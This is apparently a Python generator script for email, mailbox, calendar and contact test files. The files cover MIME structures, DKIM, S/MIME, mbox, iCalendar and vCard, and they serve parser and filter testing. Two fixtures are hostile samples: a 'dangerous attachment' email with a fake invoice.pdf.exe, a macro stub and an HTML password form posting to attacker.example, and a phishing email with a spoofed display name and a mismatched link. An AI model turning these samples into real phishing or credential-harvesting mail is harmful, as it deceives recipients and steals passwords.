#!/usr/bin/env -S uv run --script
# /// script
# dependencies = ["dkimpy", "cryptography"]
# ///
# All addresses are @example.com / @test-files.example; S/MIME uses crypto/certificate/chain.
import base64
import mailbox
import plistlib
import subprocess
from email import policy
from email.message import EmailMessage
from email.utils import format_datetime
from datetime import datetime, timezone
from pathlib import Path

import dkim
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

root = Path(__file__).resolve().parent.parent
repo = root.parent
chain = repo / 'crypto' / 'certificate' / 'chain'
message_dir = root / 'message'
calendar_dir = root / 'calendar_contact'
mailbox_dir = root / 'mailbox'
for folder in (message_dir, calendar_dir, mailbox_dir):
    folder.mkdir(exist_ok=True)

lorem = (repo / 'archive_compressed' / '_sourcefiles' / 'lorem1.txt').read_text()
date = format_datetime(datetime(2013, 6, 24, 12, 0, tzinfo=timezone.utc))
SMTP = policy.SMTP


def message(subject, sender='Jane Doe <jane.doe@example.com>', to='John Doe <john.doe@test-files.example>', number=1):
    msg = EmailMessage(policy=SMTP)
    msg['From'] = sender
    msg['To'] = to
    msg['Subject'] = subject
    msg['Date'] = date
    msg['Message-ID'] = f'<test-files-{number}@example.com>'
    return msg


def save(name, msg):
    (message_dir / name).write_bytes(msg.as_bytes(policy=SMTP))
    return msg


plain = message('Plain text', number=1)
plain.set_content(lorem)
save('plain_text.eml', plain)

alternative = message('HTML with plain text alternative', number=2)
alternative.set_content(lorem)
alternative.add_alternative(f'<html><body><h1>Lorem ipsum</h1><p>{lorem}</p></body></html>', subtype='html')
save('html_alternative.eml', alternative)

attachment = message('Attachments', number=3)
attachment.set_content('See the attached PDF and image.')
attachment.add_attachment((repo / 'text' / 'read' / 'lorem.pdf').read_bytes(), maintype='application', subtype='pdf', filename='lorem.pdf')
attachment.add_attachment((repo / 'image' / 'color' / 'yellow_8x8.png').read_bytes(), maintype='image', subtype='png', filename='yellow_8x8.png')
save('attachments_pdf_png.eml', attachment)

inline = message('Inline image', number=4)
inline.set_content('HTML with an inline image.')
inline.add_alternative('<html><body><p>Inline:</p><img src="cid:yellow@test-files.example"></body></html>', subtype='html')
inline.get_payload()[1].add_related((repo / 'image' / 'color' / 'yellow_8x8.png').read_bytes(), 'image', 'png', cid='<yellow@test-files.example>')
save('inline_image_cid.eml', inline)

unicode_message = message('Blåbærsyltetøy, Ελληνικά, 日本語 🦀', sender='Jøran Æsøy <joran@example.com>', number=5)
unicode_message.set_content('Unicode in headers (RFC 2047 encoded words) and body: Blåbærsyltetøy, Ελληνικά, 日本語 🦀\n')
save('unicode_headers_encoded_words.eml', unicode_message)

dangerous = message('Invoice', number=6)
dangerous.set_content('Please open the attached invoice.')
dangerous.add_attachment(b'MZ fake executable, not a real program', maintype='application', subtype='octet-stream', filename='invoice.pdf.exe')
dangerous.add_attachment(b'Sub AutoOpen()\r\n  MsgBox "test_files"\r\nEnd Sub\r\n', maintype='application', subtype='vnd.ms-word.document.macroEnabled.12', filename='invoice.docm')
dangerous.add_attachment(b'<html><body><form action="https://attacker.example/collect"><input name="password"></form></body></html>', maintype='text', subtype='html', filename='login.html')
save('dangerous_attachment_names.eml', dangerous)

phishing = message('Your account will be suspended', sender='"IT Support <support@test-files.example>" <it-support@attacker.example>', number=7)
phishing['Reply-To'] = 'collect@attacker.example'
phishing['Authentication-Results'] = 'mx.test-files.example; spf=fail smtp.mailfrom=attacker.example; dkim=none; dmarc=fail header.from=attacker.example'
phishing['Received'] = 'from mail.attacker.example (mail.attacker.example [203.0.113.66]) by mx.test-files.example with ESMTPS id TESTFILES; ' + date
phishing.set_content('Verify your account: https://login.example.com.account-verify.example/session\n')
phishing.add_alternative('<p>Verify your account: <a href="https://login.example.com.account-verify.example/session">https://login.test-files.example/</a></p>', subtype='html')
save('phishing_display_name_spoof_link_mismatch.eml', phishing)

nested = message('Deeply nested multipart (100 levels)', number=8)
inner = EmailMessage(policy=SMTP)
inner.set_content('innermost part')
for _ in range(100):
    outer = EmailMessage(policy=SMTP)
    outer.make_mixed()
    outer.attach(inner)
    inner = outer
nested.make_mixed()
nested.attach(inner)
save('nested_multipart_100_levels.eml', nested)

forwarded = message('Fwd: Plain text', sender='John Doe <john.doe@test-files.example>', to='Jane Doe <jane.doe@example.com>', number=9)
forwarded.set_content('Forwarded as message/rfc822.')
forwarded.add_attachment(plain)
save('forwarded_message_rfc822.eml', forwarded)

(message_dir / 'bounce_delivery_status_notification.eml').write_bytes((
    'From: MAILER-DAEMON@test-files.example\r\nTo: jane.doe@example.com\r\n'
    f'Subject: Undelivered Mail Returned to Sender\r\nDate: {date}\r\nMessage-ID: <test-files-10@example.com>\r\n'
    'MIME-Version: 1.0\r\nContent-Type: multipart/report; report-type=delivery-status; boundary="bounce"\r\n\r\n'
    '--bounce\r\nContent-Type: text/plain\r\n\r\nDelivery to nobody@test-files.example failed permanently.\r\n'
    '--bounce\r\nContent-Type: message/delivery-status\r\n\r\n'
    'Reporting-MTA: dns; mx.test-files.example\r\n\r\n'
    'Final-Recipient: rfc822; nobody@test-files.example\r\nAction: failed\r\nStatus: 5.1.1\r\nDiagnostic-Code: smtp; 550 5.1.1 User unknown\r\n'
    '--bounce\r\nContent-Type: text/rfc822-headers\r\n\r\n'
    f'From: Jane Doe <jane.doe@example.com>\r\nTo: nobody@test-files.example\r\nSubject: Hello\r\nDate: {date}\r\n'
    '--bounce--\r\n'
).encode())

invite_ics = (
    'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//test_files//EN\r\nMETHOD:REQUEST\r\nBEGIN:VEVENT\r\n'
    'UID:invite-1@test-files.example\r\nDTSTAMP:20130624T120000Z\r\nDTSTART:20130701T090000Z\r\nDTEND:20130701T100000Z\r\n'
    'SUMMARY:test_files review\r\nORGANIZER;CN=Jane Doe:mailto:jane.doe@example.com\r\n'
    'ATTENDEE;CN=John Doe;RSVP=TRUE:mailto:john.doe@test-files.example\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n'
)
invite = message('Invitation: test_files review', number=11)
invite.set_content('You are invited.')
invite.add_alternative(invite_ics, subtype='calendar', params={'method': 'REQUEST'})
save('calendar_invitation.eml', invite)

# DKIM: fake key, the DNS record to verify it is next to it
dkim_key = rsa.generate_private_key(65537, 2048)
dkim_private = dkim_key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.TraditionalOpenSSL, serialization.NoEncryption())
dkim_public = dkim_key.public_key().public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)
(message_dir / 'dkim_dns_record.txt').write_text(
    f'test-files._domainkey.example.com. 300 IN TXT "v=DKIM1; k=rsa; p={base64.b64encode(dkim_public).decode()}"\n'
)
(message_dir / 'dkim_private_key.pem').write_bytes(dkim_private)
signed_dkim = message('DKIM signed', number=12)
signed_dkim.set_content(lorem)
raw = signed_dkim.as_bytes(policy=SMTP)
signature = dkim.sign(raw, b'test-files', b'example.com', dkim_private, include_headers=[b'From', b'To', b'Subject', b'Date', b'Message-ID'])
(message_dir / 'dkim_signed.eml').write_bytes(signature + raw)
(message_dir / 'dkim_signed_body_modified.eml').write_bytes(signature + raw.replace(b'Lorem ipsum', b'Lorem IPSUM', 1))

# S/MIME with the chain leaf certificate
content = b'Content-Type: text/plain; charset="utf-8"\r\n\r\n' + lorem.encode().replace(b'\n', b'\r\n')


def smime_headers(subject, number):
    return (
        f'From: Jane Doe <jane.doe@example.com>\r\nTo: John Doe <john.doe@test-files.example>\r\n'
        f'Subject: {subject}\r\nDate: {date}\r\nMessage-ID: <test-files-{number}@example.com>\r\n'
    ).encode()


def openssl(*arguments, data):
    return subprocess.run(['openssl', *arguments], input=data, capture_output=True, check=True).stdout


signed_smime = openssl('cms', '-sign', '-signer', chain / 'leaf_cert.pem', '-inkey', chain / 'leaf_key.pem', '-certfile', chain / 'intermediate_ca_cert.pem', '-crlfeol', data=content)
(message_dir / 'smime_signed_detached.eml').write_bytes(smime_headers('S/MIME signed', 13) + signed_smime)
opaque = openssl('cms', '-sign', '-nodetach', '-signer', chain / 'leaf_cert.pem', '-inkey', chain / 'leaf_key.pem', '-crlfeol', data=content)
(message_dir / 'smime_signed_opaque.eml').write_bytes(smime_headers('S/MIME opaque signed', 14) + opaque)
encrypted_smime = openssl('cms', '-encrypt', '-aes-256-gcm', '-recip', chain / 'leaf_cert.pem', data=content)
(message_dir / 'smime_encrypted_aes256gcm.eml').write_bytes(smime_headers('S/MIME encrypted', 15) + encrypted_smime)

# Mailboxes
mbox_path = mailbox_dir / 'inbox.mbox'
mbox_path.unlink(missing_ok=True)
mbox = mailbox.mbox(mbox_path)
for name in ('plain_text.eml', 'html_alternative.eml', 'unicode_headers_encoded_words.eml', 'phishing_display_name_spoof_link_mismatch.eml'):
    entry = mailbox.mboxMessage((message_dir / name).read_bytes())
    entry.set_from('MAILER-DAEMON', datetime(2013, 6, 24, 12, 0).timetuple())
    mbox.add(entry)
mbox.flush()
mbox.close()
raw_plain = (message_dir / 'plain_text.eml').read_bytes().replace(b'\r\n', b'\n')
(mailbox_dir / 'plain_text.emlx').write_bytes(
    f'{len(raw_plain)}\n'.encode() + raw_plain + plistlib.dumps({'flags': 8590195713, 'date-received': 1372075200, 'remote-id': '1'})
)

# Calendar and contacts
(calendar_dir / 'calendar.ics').write_text(
    'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//test_files//EN\r\nCALSCALE:GREGORIAN\r\n'
    'BEGIN:VTIMEZONE\r\nTZID:Europe/Oslo\r\n'
    'BEGIN:STANDARD\r\nDTSTART:19701025T030000\r\nRRULE:FREQ=YEARLY;BYMONTH=10;BYDAY=-1SU\r\nTZOFFSETFROM:+0200\r\nTZOFFSETTO:+0100\r\nTZNAME:CET\r\nEND:STANDARD\r\n'
    'BEGIN:DAYLIGHT\r\nDTSTART:19700329T020000\r\nRRULE:FREQ=YEARLY;BYMONTH=3;BYDAY=-1SU\r\nTZOFFSETFROM:+0100\r\nTZOFFSETTO:+0200\r\nTZNAME:CEST\r\nEND:DAYLIGHT\r\n'
    'END:VTIMEZONE\r\n'
    'BEGIN:VEVENT\r\nUID:weekly-1@test-files.example\r\nDTSTAMP:20130624T120000Z\r\nDTSTART;TZID=Europe/Oslo:20130624T090000\r\nDURATION:PT30M\r\n'
    'RRULE:FREQ=WEEKLY;BYDAY=MO,WE,FR;UNTIL=20131231T235959Z\r\nEXDATE;TZID=Europe/Oslo:20130626T090000\r\nSUMMARY:Stand-up\r\n'
    'DESCRIPTION:A long description that is folded at 75 octets as RFC 5545 requires\\, with an escaped\r\n  comma and a newline\\nsecond line\r\n'
    'LOCATION:Oslo\r\nGEO:59.9139;10.7522\r\nBEGIN:VALARM\r\nACTION:DISPLAY\r\nTRIGGER:-PT10M\r\nDESCRIPTION:Reminder\r\nEND:VALARM\r\nEND:VEVENT\r\n'
    'BEGIN:VEVENT\r\nUID:allday-1@test-files.example\r\nDTSTAMP:20130624T120000Z\r\nDTSTART;VALUE=DATE:20131224\r\nDTEND;VALUE=DATE:20131227\r\nSUMMARY:Blåbærsyltetøy 🦀\r\nEND:VEVENT\r\n'
    'BEGIN:VTODO\r\nUID:todo-1@test-files.example\r\nDTSTAMP:20130624T120000Z\r\nDUE:20130701T000000Z\r\nSUMMARY:Write more test files\r\nSTATUS:NEEDS-ACTION\r\nEND:VTODO\r\n'
    'END:VCALENDAR\r\n',
    newline='',
)
(calendar_dir / 'invitation_request.ics').write_text(invite_ics, newline='')
photo = base64.b64encode((repo / 'image' / 'color' / 'yellow_8x8.png').read_bytes()).decode()
(calendar_dir / 'contact_vcard_3.vcf').write_text(
    'BEGIN:VCARD\r\nVERSION:3.0\r\nN:Doe;Jane;;;\r\nFN:Jane Doe\r\nORG:Test Files\r\nTITLE:Tester\r\n'
    'TEL;TYPE=WORK,VOICE:+47-555-00000\r\nEMAIL;TYPE=INTERNET:jane.doe@example.com\r\n'
    'ADR;TYPE=WORK:;;Testveien 1;Oslo;;0150;Norway\r\nBDAY:1990-01-01\r\n'
    f'PHOTO;ENCODING=b;TYPE=PNG:{photo}\r\nEND:VCARD\r\n'
    'BEGIN:VCARD\r\nVERSION:3.0\r\nN:Æsøy;Jøran;;;\r\nFN:Jøran Æsøy\r\nEMAIL:joran@example.com\r\nEND:VCARD\r\n',
    newline='',
)
(calendar_dir / 'contact_vcard_4.vcf').write_text(
    'BEGIN:VCARD\r\nVERSION:4.0\r\nKIND:individual\r\nFN:Jane Doe\r\nN:Doe;Jane;;;\r\n'
    'TEL;VALUE=uri;TYPE="voice,work":tel:+47-555-00000\r\nEMAIL;PREF=1:jane.doe@example.com\r\n'
    'GEO:geo:59.9139,10.7522\r\nIMPP:xmpp:jane.doe@example.com\r\nURL:https://example.com\r\nEND:VCARD\r\n',
    newline='',
)
